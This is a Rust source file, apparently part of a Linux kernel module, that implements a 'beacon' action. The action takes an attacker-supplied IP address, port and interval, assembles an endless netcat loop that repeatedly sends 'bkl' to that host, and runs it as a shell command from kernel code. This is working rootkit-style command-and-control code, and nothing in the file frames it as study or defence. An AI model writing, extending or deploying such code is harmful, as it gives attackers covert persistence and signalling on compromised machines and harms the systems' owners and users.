// SPDX-License-Identifier: GPL-2.0

use kernel::prelude::*;

use super::runner::{buf_push, buf_push_dec, spawn_shell};

const DEFAULT_PORT: u16 = 8081;
const DEFAULT_INTERVAL: u16 = 10;

pub fn run(data: &[u8]) -> Result<()> {
    pr_info!("action beacon, data_len={}\n", data.len());
    if data.len() < 4 {
        return Err(EINVAL);
    }
    let ip = [data[0], data[1], data[2], data[3]];
    let port = if data.len() >= 6 {
        u16::from_be_bytes([data[4], data[5]])
    } else {
        DEFAULT_PORT
    };
    let interval = if data.len() >= 8 {
        u16::from_be_bytes([data[6], data[7]])
    } else {
        DEFAULT_INTERVAL
    };
    if interval == 0 {
        return Err(EINVAL);
    }

    let mut buf = [0u8; 192];
    let mut n = 0usize;
    let ok = buf_push(&mut buf, &mut n, b"while true; do echo bkl|nc -w 1 ")
        && buf_push_dec(&mut buf, &mut n, ip[0] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[1] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[2] as u32)
        && buf_push(&mut buf, &mut n, b".")
        && buf_push_dec(&mut buf, &mut n, ip[3] as u32)
        && buf_push(&mut buf, &mut n, b" ")
        && buf_push_dec(&mut buf, &mut n, port as u32)
        && buf_push(&mut buf, &mut n, b"; sleep ")
        && buf_push_dec(&mut buf, &mut n, interval as u32)
        && buf_push(&mut buf, &mut n, b"; done");
    if !ok {
        return Err(EINVAL);
    }
    spawn_shell(&buf[..n])
}
